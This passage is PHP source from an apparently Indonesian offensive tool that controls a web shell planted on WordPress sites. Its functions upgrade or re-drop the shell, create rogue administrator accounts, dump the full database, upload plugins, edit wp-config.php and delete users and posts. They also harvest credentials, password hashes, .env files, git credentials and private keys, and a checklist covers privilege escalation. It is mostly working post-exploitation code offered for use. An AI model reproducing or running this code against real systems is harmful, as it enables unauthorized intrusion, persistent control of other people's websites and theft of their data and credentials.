    $origin = ($pu['scheme'] ?? 'http') . '://' . $pu['host'] . (isset($pu['port']) ? ':' . $pu['port'] : '');
    $dir = rtrim(str_replace('\\', '/', dirname($pu['path'] ?? '/')), '/');
    return $origin . $dir . '/' . $basename;
}

/** upgrade shell lama (v1/v2/v3) di target jadi shell v4: tulis ulang payload ke file shell sendiri + state baru (kunci baru). */
function cmd_upgrade(Http $h, array $opts) {
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('upgrade', null); if (!empty($opts['_soft'])) return false; exit(1); }
    $si = shell_quick_info($h, $shellUrl);
    if (!$si) {
        bad('shell tidak merespons ?bbhx=info (shell v1) — tidak bisa upgrade lewat write');
        dim('pasang ulang: action shell / exploit (atau pakai jalur editor)');
        record('upgrade', null);
        if (!empty($opts['_soft'])) return false;
        exit(1);
    }
    $ver = (int) ($si['shell_version'] ?? 2);
    $st = load_state($h->base);
    $oldKey = (string) ($opts['key'] ?? '');
    if ($oldKey === '' && ($st['shell']['url'] ?? '') === $shellUrl) $oldKey = (string) ($st['shell']['key'] ?? '');
    head('UPGRADE');
    if ($ver >= 4 && empty($opts['force'])) {
        ok('shell sudah v' . $ver . ' (tidak perlu upgrade; --force buat tulis ulang + kunci baru)');
        if ($oldKey !== '') dim('panel: ' . shell_url_action($shellUrl, 'panel', ['k' => $oldKey]));
        record('upgrade', ['url' => $shellUrl, 'from' => $ver, 'to' => $ver, 'changed' => false]);
        return true;
    }
    $self = (string) ($si['self'] ?? '');
    if ($self === '') { bad('path shell (self) tidak ada di info — tidak bisa upgrade'); record('upgrade', null); if (!empty($opts['_soft'])) return false; exit(1); }
    $key = shell_key();
    $payload = shell_code($key);
    $len = strlen($payload);
    info('shell v' . $ver . ' -> v4: ' . $self . ' (' . $len . ' byte)');

    // 1) tulis ulang file shell sendiri (write base64 form POST)
    $r = $h->request(shell_url_action($shellUrl, 'write', ['f' => $self]), ['d' => base64_encode($payload)]);
    $j = json_decode($r['body'], true);
    if (!is_array($j) || empty($j['ok']) || (int) ($j['bytes'] ?? 0) !== $len) {
        warn('tulis in-place gagal: ' . (is_array($j) && isset($j['error']) ? $j['error'] : 'code ' . $r['code'] . ' ' . substr(trim($r['body']), 0, 120)));
    }
    $si2 = shell_quick_info($h, $shellUrl);
    if ($si2 && (int) ($si2['shell_version'] ?? 0) >= 4 && verify_shell($h, $shellUrl)) {
        $shell = ['url' => $shellUrl, 'type' => ($st['shell']['type'] ?? 'upgraded'), 'user' => ($st['shell']['user'] ?? null), 'key' => $key, 'sv' => 4];
        save_state($h->base, ['shell' => $shell]);
        ok('upgrade OK: shell v4 aktif (exec_engine=' . (($si2['exec_engine'] ?? '') ?: '-') . ')');
        dim('panel: ' . shell_url_action($shellUrl, 'panel', ['k' => $key]));
        record('upgrade', ['url' => $shellUrl, 'from' => $ver, 'to' => 4, 'changed' => true, 'in_place' => true]);
        return true;
    }
    if ($si2 && verify_shell($h, $shellUrl)) {
        warn('file sudah ditulis tapi shell masih melaporkan v' . (int) ($si2['shell_version'] ?? 0) . ' (opcache? coba lagi / fallback file baru)');
    }

    // 2) fallback: tulis shell v4 sebagai file baru di folder yang sama
    $name = 'bbhx-' . bin2hex(random_bytes(4)) . '.php';
    $newPath = rtrim(str_replace('\\', '/', dirname($self)), '/') . '/' . $name;
    $newUrl = shell_sibling_url($shellUrl, $name);
    if ($newUrl === '') { bad('upgrade gagal: tidak bisa susun URL file baru'); record('upgrade', null); if (!empty($opts['_soft'])) return false; exit(1); }
    info('fallback: tulis shell v4 baru di ' . $newPath);
    $r2 = $h->request(shell_url_action($shellUrl, 'write', ['f' => $newPath]), ['d' => base64_encode($payload)]);
    $j2 = json_decode($r2['body'], true);
    if (!is_array($j2) || empty($j2['ok'])) {
        bad('upgrade gagal: ' . (is_array($j2) && isset($j2['error']) ? $j2['error'] : 'code ' . $r2['code'] . ' ' . substr(trim($r2['body']), 0, 120)));
        record('upgrade', null);
        if (!empty($opts['_soft'])) return false;
        exit(1);
    }
    $si3 = shell_quick_info($h, $newUrl);
    if (!$si3 || (int) ($si3['shell_version'] ?? 0) < 4 || !verify_shell($h, $newUrl)) {
        bad('upgrade gagal: shell baru di ' . $newUrl . ' tidak merespons sebagai v4 (file .php tidak dieksekusi di folder itu?)');
        dim('file baru: ' . $newPath . ' — hapus manual kalau tidak dipakai');
        record('upgrade', ['url' => $shellUrl, 'fallback_file' => $newPath, 'changed' => false]);
        if (!empty($opts['_soft'])) return false;
        exit(1);
    }
    $shell = ['url' => $newUrl, 'type' => ($st['shell']['type'] ?? 'upgraded') . ' [upgrade]', 'user' => ($st['shell']['user'] ?? null), 'key' => $key, 'sv' => 4];
    save_state($h->base, ['shell' => $shell]);
    ok('upgrade OK: shell v4 aktif di ' . $newUrl . ' (exec_engine=' . (($si3['exec_engine'] ?? '') ?: '-') . ')');
    dim('panel: ' . shell_url_action($newUrl, 'panel', ['k' => $key]));
    $rm = $h->request(shell_url_action($newUrl, 'rm', ['f' => $self]));
    $jr = json_decode($rm['body'], true);
    if (is_array($jr) && !empty($jr['ok'])) dim('shell lama dihapus: ' . $self);
    else warn('shell lama tidak terhapus otomatis: ' . $self . ' (hapus manual)');
    record('upgrade', ['url' => $newUrl, 'old_url' => $shellUrl, 'from' => $ver, 'to' => 4, 'changed' => true, 'in_place' => false]);
    return true;
}

/** bikin user WP (default administrator) lewat wp_insert_user di shell v3. */
function cmd_wpadmin(Http $h, array $opts) {
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('wpadmin', null); if (!empty($opts['_soft'])) return false; exit(1); }
    $u = trim((string) ($opts['wp_user'] ?? ''));
    if ($u === '') $u = 'bbhx_' . bin2hex(random_bytes(3));
    $p = (string) ($opts['wp_pass'] ?? '');
    if ($p === '') $p = bin2hex(random_bytes(8));
    $e = trim((string) ($opts['wp_email'] ?? ''));
    $role = trim((string) ($opts['wp_role'] ?? 'administrator'));
    if ($role === '') $role = 'administrator';
    $r = $h->request(shell_url_action($shellUrl, 'wpadmin'), ['u' => $u, 'p' => $p, 'e' => $e, 'role' => $role]);
    $j = json_decode($r['body'], true);
    head('WPADMIN: ' . $u);
    if (!is_array($j)) {
        bad('respons bukan JSON (code ' . $r['code'] . '): ' . substr(trim($r['body']), 0, 120));
        dim('wpadmin butuh shell v4; upgrade dulu: action upgrade');
        record('wpadmin', null);
        if (!empty($opts['_soft'])) return false;
        exit(1);
    }
    if (empty($j['ok'])) { bad('gagal bikin admin: ' . ($j['error'] ?? '?')); record('wpadmin', $j); if (!empty($opts['_soft'])) return false; exit(1); }
    ok('user dibuat: #' . ($j['id'] ?? '?') . ' ' . ($j['user_login'] ?? $u) . ' <' . ($j['user_email'] ?? '') . '> role=' . implode(',', (array) ($j['roles'] ?? [])));
    say(col('   login : ', 'br'), $u . ' / ' . $p, 'w');
    dim('login: ' . $h->base . '/wp-login.php');
    record('wpadmin', ['id' => $j['id'] ?? null, 'user_login' => $j['user_login'] ?? $u, 'user_pass' => $p, 'user_email' => $j['user_email'] ?? $e, 'roles' => $j['roles'] ?? [], 'url' => $shellUrl]);
    return true;
}

/** daftar plugin WP + status aktif lewat shell v3 (get_plugins + active_plugins). */
function cmd_wpplugins(Http $h, array $opts) {
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('wpplugins', null); exit(1); }
    $r = $h->request(shell_url_action($shellUrl, 'wpplugins'));
    $j = json_decode($r['body'], true);
    head('WP PLUGINS');
    if (!is_array($j) || empty($j['ok'])) {
        bad('wpplugins gagal (code ' . $r['code'] . '): ' . (is_array($j) && isset($j['error']) ? $j['error'] : substr(trim($r['body']), 0, 120)));
        if (!is_array($j)) dim('wpplugins butuh shell v4; upgrade dulu: action upgrade');
        record('wpplugins', is_array($j) ? $j : null);
        exit(1);
    }
    $rows = [];
    foreach ((array) ($j['items'] ?? []) as $it) {
        $rows[] = [(!empty($it['active']) ? '*' : ' '), (string) ($it['name'] ?? ''), (string) ($it['version'] ?? ''), (string) ($it['file'] ?? '')];
    }
    print_table_rows(['A', 'NAME', 'VERSION', 'FILE'], $rows, [1 => 44, 2 => 16, 3 => 64]);
    dim(count($rows) . ' plugin(s) — * = aktif');
    record('wpplugins', $j);
}

/** jalanin WP-CLI di target lewat shell v3 (wp di PATH / wp-cli.phar di docroot). */
function cmd_wpcli(Http $h, array $opts) {
    global $G;
    $args = trim((string) ($opts['cmd'] ?? ''));
    if ($args === '') { bad('pakai --cmd "plugin list"'); exit(1); }
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('wpcli', null); exit(1); }
    $r = $h->request(shell_url_action($shellUrl, 'wpcli'), ['c' => $args]);
    $j = json_decode($r['body'], true);
    head('WPCLI: wp ' . $args);
    if (!is_array($j)) {
        bad('respons bukan JSON (code ' . $r['code'] . '): ' . substr(trim($r['body']), 0, 120));
        dim('wpcli butuh shell v4; upgrade dulu: action upgrade');
        record('wpcli', null);
        exit(1);
    }
    if (empty($j['ok'])) { bad('wp-cli gagal: ' . ($j['error'] ?? '?')); record('wpcli', $j); exit(1); }
    if (!$G['json']) fwrite(STDOUT, rtrim((string) ($j['output'] ?? '')) . PHP_EOL);
    record('wpcli', ['args' => $args, 'cmd' => $j['cmd'] ?? '', 'output' => $j['output'] ?? '']);
}

/** dump database target (semua tabel / subset) ke file SQL lokal lewat shell v3. */
function cmd_dump(Http $h, array $opts) {
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('dump', null); if (!empty($opts['_soft'])) return false; exit(1); }
    $tables = trim((string) ($opts['tables'] ?? ''));
    $out = ($opts['out'] !== null && $opts['out'] !== '') ? $opts['out']
        : 'bbhx_dump_' . preg_replace('/[^a-zA-Z0-9]+/', '_', (string) parse_url($h->base, PHP_URL_HOST)) . '.sql';
    $r = $h->request(shell_url_action($shellUrl, 'dump', ['t' => $tables]), null);
    if ($r['code'] !== 200 || !starts_with($r['body'], '-- bbhx dump')) {
        $j = json_decode($r['body'], true);
        bad('dump gagal (code ' . $r['code'] . '): ' . (is_array($j) && isset($j['error']) ? $j['error'] : substr(trim($r['body']), 0, 140)));
        if (!is_array($j)) dim('dump butuh shell v4; upgrade dulu: action upgrade');
        record('dump', null);
        if (!empty($opts['_soft'])) return false;
        exit(1);
    }
    $dir = dirname($out);
    if ($dir !== '' && $dir !== '.' && !is_dir($dir)) @mkdir($dir, 0755, true);
    $n = @file_put_contents($out, $r['body']);
    if ($n === false) { bad('gagal tulis lokal: ' . $out); record('dump', null); if (!empty($opts['_soft'])) return false; exit(1); }
    head('DUMP OK');
    ok($out . ' (' . $n . ' bytes' . ($tables !== '' ? ', tabel: ' . $tables : '') . ')');
    record('dump', ['local' => $out, 'bytes' => $n, 'tables' => $tables]);
    return true;
}

/** daftar theme WP + theme aktif lewat shell (wp_get_themes). */
function cmd_wpthemes(Http $h, array $opts) {
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('wpthemes', null); exit(1); }
    $r = $h->request(shell_url_action($shellUrl, 'wpthemes'));
    $j = json_decode($r['body'], true);
    head('WP THEMES');
    if (!is_array($j) || empty($j['ok'])) {
        bad('wpthemes gagal (code ' . $r['code'] . '): ' . (is_array($j) && isset($j['error']) ? $j['error'] : substr(trim($r['body']), 0, 120)));
        if (!is_array($j)) dim('wpthemes butuh shell v4; upgrade dulu: action upgrade');
        record('wpthemes', is_array($j) ? $j : null);
        exit(1);
    }
    $rows = [];
    foreach ((array) ($j['items'] ?? []) as $it) {
        $rows[] = [(!empty($it['active']) ? '*' : ' '), (string) ($it['slug'] ?? ''), (string) ($it['name'] ?? ''), (string) ($it['version'] ?? '')];
    }
    print_table_rows(['A', 'SLUG', 'NAME', 'VERSION'], $rows, [1 => 32, 2 => 44, 3 => 16]);
    dim(count($rows) . ' theme(s) — aktif: ' . (($j['current'] ?? '') ?: '?'));
    record('wpthemes', $j);
}

/** aktif/nonaktif/hapus/upload plugin WP lewat shell (wpplugin). */
function cmd_wpplugin(Http $h, array $opts) {
    $op = strtolower(trim((string) ($opts['op'] ?? '')));
    if (!in_array($op, ['activate', 'deactivate', 'delete', 'upload'], true)) {
        bad('pakai --op activate|deactivate|delete|upload [--plugin FILE] (upload: --local ZIP)');
        exit(1);
    }
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('wpplugin', null); exit(1); }
    $params = ['op' => $op];
    $file = trim((string) ($opts['plugin'] ?? ''));
    if ($op === 'upload') {
        $zip = (string) ($opts['local'] ?? '');
        if ($zip === '' || !is_file($zip)) { bad('upload: kasih --local <file.zip>'); exit(1); }
        $params['zip'] = base64_encode((string) file_get_contents($zip));
        info('upload ' . $zip . ' (' . filesize($zip) . ' byte) -> wp-content/plugins');
    } else {
        if ($file === '') { bad('kasih --plugin <file relatif thd wp-content/plugins> (lihat wpplugins)'); exit(1); }
        $params['file'] = $file;
    }
    $r = $h->request(shell_url_action($shellUrl, 'wpplugin', $params));
    $j = json_decode($r['body'], true);
    head('WP PLUGIN: ' . $op . ($file !== '' ? ' ' . $file : ''));
    if (!is_array($j)) {
        bad('respons bukan JSON (code ' . $r['code'] . '): ' . substr(trim($r['body']), 0, 120));
        dim('wpplugin butuh shell v4; upgrade dulu: action upgrade');
        record('wpplugin', null);
        exit(1);
    }
    if (empty($j['ok'])) { bad($op . ' gagal: ' . ($j['error'] ?? '?')); record('wpplugin', $j); exit(1); }
    ok('OK: ' . $op . ' ' . (($j['plugin'] ?? '') !== '' ? $j['plugin'] : ($j['dir'] ?? '')));
    if (isset($j['active'])) dim('aktif: ' . (!empty($j['active']) ? 'ya' : 'tidak'));
    if (!empty($j['warning'])) warn('catatan: ' . $j['warning']);
    if (!empty($j['files'])) dim('file ter-unzip: ' . $j['files'] . (($j['note'] ?? '') !== '' ? ' — ' . $j['note'] : ''));
    record('wpplugin', $j);
}

/** daftar post/page/attachment WP lewat shell (wpposts). */
function cmd_wpposts(Http $h, array $opts) {
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('wpposts', null); exit(1); }
    $type = trim((string) ($opts['type'] ?? '')); if ($type === '') $type = 'post';
    $status = trim((string) ($opts['status'] ?? '')); if ($status === '') $status = 'any';
    $limit = (int) ($opts['limit'] ?? 0); if ($limit <= 0) $limit = 50;
    $q = trim((string) ($opts['search'] ?? ''));
    $r = $h->request(shell_url_action($shellUrl, 'wpposts', ['type' => $type, 'status' => $status, 'n' => $limit, 'q' => $q]));
    $j = json_decode($r['body'], true);
    head('WP POSTS (' . $type . ' / ' . $status . ')');
    if (!is_array($j) || empty($j['ok'])) {
        bad('wpposts gagal (code ' . $r['code'] . '): ' . (is_array($j) && isset($j['error']) ? $j['error'] : substr(trim($r['body']), 0, 120)));
        if (!is_array($j)) dim('wpposts butuh shell v4; upgrade dulu: action upgrade');
        record('wpposts', is_array($j) ? $j : null);
        exit(1);
    }
    $rows = [];
    foreach ((array) ($j['items'] ?? []) as $p) {
        $rows[] = [(string) ($p['id'] ?? ''), (string) ($p['title'] ?? ''), (string) ($p['type'] ?? ''), (string) ($p['status'] ?? ''), (string) ($p['date'] ?? ''), (string) ($p['url'] ?? '')];
    }
    print_table_rows(['ID', 'TITLE', 'TYPE', 'STATUS', 'DATE', 'URL'], $rows, [1 => 56, 5 => 56]);
    dim(count($rows) . ' item(s)');
    record('wpposts', $j);
}

/** bikin/ubah/hapus post WP lewat shell (wppost). */
function cmd_wppost(Http $h, array $opts) {
    $op = strtolower(trim((string) ($opts['op'] ?? '')));
    if (!in_array($op, ['create', 'update', 'delete'], true)) {
        bad('pakai --op create|update|delete [--id N] [--title T] [--content C|--local FILE] [--status publish] [--type post]');
        exit(1);
    }
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('wppost', null); exit(1); }
    $params = ['op' => $op];
    if ($op === 'delete') {
        $id = (int) ($opts['id'] ?? 0);
        if ($id <= 0) { bad('delete butuh --id N'); exit(1); }
        $params['id'] = $id;
    } else {
        if ($op === 'update') {
            $id = (int) ($opts['id'] ?? 0);
            if ($id <= 0) { bad('update butuh --id N'); exit(1); }
            $params['id'] = $id;
        }
        if ($opts['title'] !== null) $params['title'] = (string) $opts['title'];
        if ($opts['status'] !== null && $opts['status'] !== '') $params['status'] = (string) $opts['status'];
        if ($opts['type'] !== null && $opts['type'] !== '') $params['type'] = (string) $opts['type'];
        if ($opts['content'] !== null) $params['content'] = (string) $opts['content'];
        elseif ($opts['local'] !== null && $opts['local'] !== '') {
            if (!is_file($opts['local'])) { bad('file konten tidak ada: ' . $opts['local']); exit(1); }
            $params['content'] = (string) file_get_contents($opts['local']);
        }
        if ($op === 'create' && !isset($params['title']) && !isset($params['content'])) { bad('create butuh --title dan/atau --content'); exit(1); }
    }
    $r = $h->request(shell_url_action($shellUrl, 'wppost', ['op' => $op]), $params);
    $j = json_decode($r['body'], true);
    head('WP POST: ' . $op . (isset($params['id']) ? ' #' . $params['id'] : ''));
    if (!is_array($j)) {
        bad('respons bukan JSON (code ' . $r['code'] . '): ' . substr(trim($r['body']), 0, 120));
        dim('wppost butuh shell v4; upgrade dulu: action upgrade');
        record('wppost', null);
        exit(1);
    }
    if (empty($j['ok'])) { bad($op . ' gagal: ' . ($j['error'] ?? '?')); record('wppost', $j); exit(1); }
    if ($op === 'delete') ok('post #' . ($j['id'] ?? '?') . ' dihapus (force=' . (!empty($j['force']) ? '1' : '0') . ')');
    else ok('post #' . ($j['id'] ?? '?') . ' ' . $op . (!empty($j['url']) ? ' — ' . $j['url'] : ''));
    record('wppost', $j);
}

/** lihat/edit define di wp-config.php lewat shell (wpconfig). */
function cmd_wpconfig(Http $h, array $opts) {
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('wpconfig', null); exit(1); }
    head('WP-CONFIG');
    if (!empty($opts['restore'])) {
        $r = $h->request(shell_url_action($shellUrl, 'wpconfig', ['restore' => '1']));
        $j = json_decode($r['body'], true);
        if (!is_array($j)) {
            bad('respons bukan JSON (code ' . $r['code'] . '): ' . substr(trim($r['body']), 0, 120));
            dim('wpconfig butuh shell v4; upgrade dulu: action upgrade');
            record('wpconfig', null);
            exit(1);
        }
        if (empty($j['ok'])) { bad('restore gagal: ' . ($j['error'] ?? '?')); record('wpconfig', $j); exit(1); }
        ok('wp-config.php di-restore dari ' . ($j['restored_from'] ?? '?'));
        record('wpconfig', $j);
        return;
    }
    if ($opts['set'] !== null) {
        $kv = (string) $opts['set'];
        $pos = strpos($kv, '=');
        if ($pos === false) { bad('format --set KONSTANTA=NILAI'); exit(1); }
        $key = trim(substr($kv, 0, $pos)); $val = substr($kv, $pos + 1);
        if ($key === '') { bad('nama konstanta kosong'); exit(1); }
        $r = $h->request(shell_url_action($shellUrl, 'wpconfig'), ['set' => $key, 'val' => $val]);
        $j = json_decode($r['body'], true);
        if (!is_array($j)) {
            bad('respons bukan JSON (code ' . $r['code'] . '): ' . substr(trim($r['body']), 0, 120));
            dim('wpconfig butuh shell v4; upgrade dulu: action upgrade');
            record('wpconfig', null);
            exit(1);
        }
        if (empty($j['ok'])) { bad('set gagal: ' . ($j['error'] ?? '?')); record('wpconfig', $j); exit(1); }
        ok('define ' . $key . ' ' . ($j['action'] ?? '?') . ' (backup: ' . ($j['backup'] ?? '?') . ')');
        record('wpconfig', $j);
        return;
    }
    $r = $h->request(shell_url_action($shellUrl, 'wpconfig'));
    $j = json_decode($r['body'], true);
    if (!is_array($j) || empty($j['ok'])) {
        bad('wpconfig gagal (code ' . $r['code'] . '): ' . (is_array($j) && isset($j['error']) ? $j['error'] : substr(trim($r['body']), 0, 120)));
        if (!is_array($j)) dim('wpconfig butuh shell v4; upgrade dulu: action upgrade');
        record('wpconfig', is_array($j) ? $j : null);
        exit(1);
    }
    ok('path: ' . ($j['path'] ?? '?') . ' | writable=' . (!empty($j['writable']) ? 'ya' : 'tidak') . ' | prefix=' . (($j['table_prefix'] ?? '') ?: '?') . ' | backup=' . (!empty($j['backup']) ? 'ada' : '-'));
    $rows = [];
    foreach ((array) ($j['defines'] ?? []) as $k => $v) $rows[] = [(string) $k, (string) $v];
    print_table_rows(['DEFINE', 'VALUE'], $rows, [0 => 28, 1 => 72]);
    dim(count($rows) . ' define string; ubah: --set NAMA=NILAI | restore: --restore');
    record('wpconfig', $j);
}

/** daftar user WP lewat shell (wpusers). */
function cmd_wpusers(Http $h, array $opts) {
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('wpusers', null); exit(1); }
    $r = $h->request(shell_url_action($shellUrl, 'wpusers'));
    $j = json_decode($r['body'], true);
    head('WP USERS');
    if (!is_array($j) || empty($j['ok'])) {
        bad('wpusers gagal (code ' . $r['code'] . '): ' . (is_array($j) && isset($j['error']) ? $j['error'] : substr(trim($r['body']), 0, 120)));
        if (!is_array($j)) dim('wpusers butuh shell v4; upgrade dulu: action upgrade');
        record('wpusers', is_array($j) ? $j : null);
        exit(1);
    }
    $rows = [];
    foreach ((array) ($j['items'] ?? []) as $u) {
        $rows[] = [(string) ($u['id'] ?? ''), (string) ($u['login'] ?? ''), (string) ($u['email'] ?? ''), implode(',', (array) ($u['roles'] ?? [])), (string) ($u['registered'] ?? '')];
    }
    print_table_rows(['ID', 'LOGIN', 'EMAIL', 'ROLES', 'REGISTERED'], $rows, [2 => 40, 4 => 19]);
    dim(count($rows) . ' user(s); hapus: wpuserdel --wp-user LOGIN [--reassign ID]');
    record('wpusers', $j);
}

/** hapus user WP lewat shell (wpuserdel). */
function cmd_wpuserdel(Http $h, array $opts) {
    $login = trim((string) ($opts['wp_user'] ?? ''));
    $id = (int) ($opts['id'] ?? 0);
    if ($login === '' && $id <= 0) { bad('pakai --wp-user LOGIN atau --id N [--reassign ID]'); exit(1); }
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('wpuserdel', null); exit(1); }
    $params = ['login' => $login];
    if ($id > 0) $params['id'] = $id;
    if ((int) ($opts['reassign'] ?? 0) > 0) $params['reassign'] = (int) $opts['reassign'];
    $r = $h->request(shell_url_action($shellUrl, 'wpuserdel', $params));
    $j = json_decode($r['body'], true);
    head('WP USER DEL: ' . ($login !== '' ? $login : '#' . $id));
    if (!is_array($j)) {
        bad('respons bukan JSON (code ' . $r['code'] . '): ' . substr(trim($r['body']), 0, 120));
        dim('wpuserdel butuh shell v4; upgrade dulu: action upgrade');
        record('wpuserdel', null);
        exit(1);
    }
    if (empty($j['ok'])) { bad('hapus user gagal: ' . ($j['error'] ?? '?')); record('wpuserdel', $j); exit(1); }
    ok('user dihapus: #' . ($j['id'] ?? '?') . ' ' . ($j['login'] ?? '') . (!empty($j['reassign']) ? ' (konten dipindah ke #' . $j['reassign'] . ')' : ' (konten ikut dihapus)'));
    record('wpuserdel', $j);
}

/** Panggil aksi shell v4 yang balikin JSON (harvest/privesc/pivot/persist/cleanup/wipe). */
function shell_new_action(Http $h, $shellUrl, $action, array $params = []) {
    $r = $h->request(shell_url_action($shellUrl, $action, $params));
    $j = json_decode($r['body'], true);
    return [is_array($j) ? $j : null, $r];
}

/** HARVEST: wp-config creds, wp_users hash, option sensitif, .env, .git/config, private key, backup, log, env var. */
function cmd_harvest(Http $h, array $opts) {
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('harvest', null); if (!empty($opts['_soft'])) return false; exit(1); }
    list($j, $r) = shell_new_action($h, $shellUrl, 'harvest');
    head('HARVEST');
    if (!is_array($j) || empty($j['ok'])) {
        bad('harvest gagal (code ' . $r['code'] . '): ' . (is_array($j) && isset($j['error']) ? $j['error'] : substr(trim($r['body']), 0, 160)));
        if (!is_array($j)) dim('harvest butuh payload shell v4 terbaru; upgrade dulu: action upgrade --force');
        record('harvest', is_array($j) ? $j : null);
        if (!empty($opts['_soft'])) return false;
        exit(1);
    }
    $cfg = (array) ($j['wp_config'] ?? []);
    if (!empty($cfg['found'])) {
        ok('wp-config: ' . ($cfg['path'] ?? '?') . ' | prefix ' . (($cfg['table_prefix'] ?? '') ?: '?') . ' | writable=' . (!empty($cfg['writable']) ? 'ya' : 'tidak'));
        foreach ((array) ($cfg['secrets'] ?? []) as $k => $v) {
            if (is_string($v) && $v !== '' && stripos((string) $k, 'SALT') === false) say(col('   define   ', 'br'), $k . ' = ' . $v, 'w');
        }
    } else {
        warn('wp-config.php tidak ketemu dari shell');
    }
    $db = (array) ($j['db'] ?? []);
    if (!empty($db['ok'])) {
        $users = (array) ($db['users'] ?? []);
        $optsDb = (array) ($db['options'] ?? []);
        ok('db: ' . count($users) . ' user | ' . count($optsDb) . ' option sensitif | ' . (int) ($db['spam_comments'] ?? 0) . ' komentar bbhx');
        foreach ($users as $u) {
            say(col('   user     ', 'br'), '#' . ($u['id'] ?? '?') . ' ' . ($u['login'] ?? '') . ' [' . ($u['hash_type'] ?? '?') . '] ' . substr((string) ($u['hash'] ?? ''), 0, 36) . '... ' . ($u['email'] ?? ''), 'w');
        }
        foreach ($optsDb as $o) {
            say(col('   option   ', 'br'), ($o['name'] ?? '') . ' = ' . substr((string) ($o['value'] ?? ''), 0, 140), 'w');
        }
    } else {
        warn('DB: ' . ($db['error'] ?? 'tidak tersedia'));
    }
    foreach ((array) ($j['env'] ?? []) as $e) {
        say(col('   env      ', 'br'), ($e['path'] ?? '') . ' (' . count((array) ($e['vars'] ?? [])) . ' var)', 'w');
        foreach ((array) ($e['vars'] ?? []) as $k => $v) dim('      ' . $k . '=' . substr((string) $v, 0, 100));
    }
    foreach ((array) ($j['git'] ?? []) as $g) {
        say(col('   git      ', 'br'), ($g['path'] ?? '') . ' ' . implode(', ', (array) ($g['remotes'] ?? [])) . (!empty($g['has_credentials']) ? ' [ADA KREDENSIAL!]' : ''), 'w');
    }
    foreach ((array) ($j['keys'] ?? []) as $k) {
        say(col('   key      ', 'br'), ($k['path'] ?? '') . ' (' . ($k['bytes'] ?? '?') . ' b)' . (!empty($k['private']) ? ' [PRIVATE KEY]' : ''), 'w');
    }
    $bk = (array) ($j['backups'] ?? []);
    if ($bk) {
        say(col('   backup   ', 'br'), count($bk) . ' file' . (!empty($j['backups_truncated']) ? ' (dipotong)' : ''), 'w');
        foreach (array_slice($bk, 0, 15) as $b) dim('      ' . ($b['path'] ?? '') . ' (' . ($b['bytes'] ?? '?') . ' b)');
    }
    foreach ((array) ($j['logs'] ?? []) as $l) dim('   log        ' . ($l['path'] ?? '') . ' (' . ($l['bytes'] ?? '?') . ' b)');
    $ev = (array) ($j['env_vars'] ?? []);
    if ($ev) say(col('   env var  ', 'br'), implode(', ', array_keys($ev)), 'w');
    record('harvest', $j);
    return true;
}

/** PRIVESC: checklist cepat naik hak di target (sudo, SUID/SGID, getcap, cron, docker, shadow, wp-config, env). */
function cmd_privesc(Http $h, array $opts) {
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('privesc', null); exit(1); }
    list($j, $r) = shell_new_action($h, $shellUrl, 'privesc');
    head('PRIVESC');
    if (!is_array($j) || empty($j['ok'])) {
        bad('privesc gagal (code ' . $r['code'] . '): ' . (is_array($j) && isset($j['error']) ? $j['error'] : substr(trim($r['body']), 0, 160)));
        if (!is_array($j)) dim('privesc butuh payload shell v4 terbaru; upgrade dulu: action upgrade --force');
        record('privesc', is_array($j) ? $j : null);
        exit(1);
    }
    $root = !empty($j['root']);
    ($root ? 'ok' : 'info')('user: ' . ($j['user'] ?? '?') . ' | uid=' . ($j['uid'] ?? '?') . ' gid=' . ($j['gid'] ?? '?') . ' | os=' . ($j['os'] ?? '?'));
    dim('uname: ' . ($j['uname'] ?? '?'));
    if (!empty($j['id'])) dim('id: ' . substr(preg_replace('/\s+/', ' ', (string) $j['id']), 0, 240));
    if (!empty($j['wp_config'])) say(col('   wp-config ', 'br'), ($j['wp_config']['path'] ?? '') . ' writable=' . (!empty($j['wp_config']['writable']) ? 'ya' : 'tidak'), 'w');
    if (!empty($j['docker_sock'])) say(col('   docker    ', 'br'), ($j['docker_sock']['path'] ?? '') . ' writable=' . (!empty($j['docker_sock']['writable']) ? 'ya' : 'tidak'), 'w');
    if (!empty($j['shadow_readable'])) say(col('   shadow    ', 'br'), '/etc/shadow READABLE', 'r');
    if (!empty($j['sudo'])) { say(col('   sudo -n -l', 'br'), '', 'w'); foreach (preg_split('/\r\n|\r|\n/', (string) $j['sudo']) as $ln) if (trim($ln) !== '') dim('      ' . trim($ln)); }
    $suid = (array) ($j['suid'] ?? []);
    if ($suid) { say(col('   suid/sgid ', 'br'), count($suid) . ' file', 'w'); foreach (array_slice($suid, 0, 25) as $s) dim('      ' . $s); }
    $caps = (array) ($j['caps'] ?? []);
    if ($caps) { say(col('   caps      ', 'br'), count($caps) . ' file', 'w'); foreach (array_slice($caps, 0, 15) as $c) dim('      ' . $c); }
    $cw = (array) ($j['cron_writable'] ?? []);
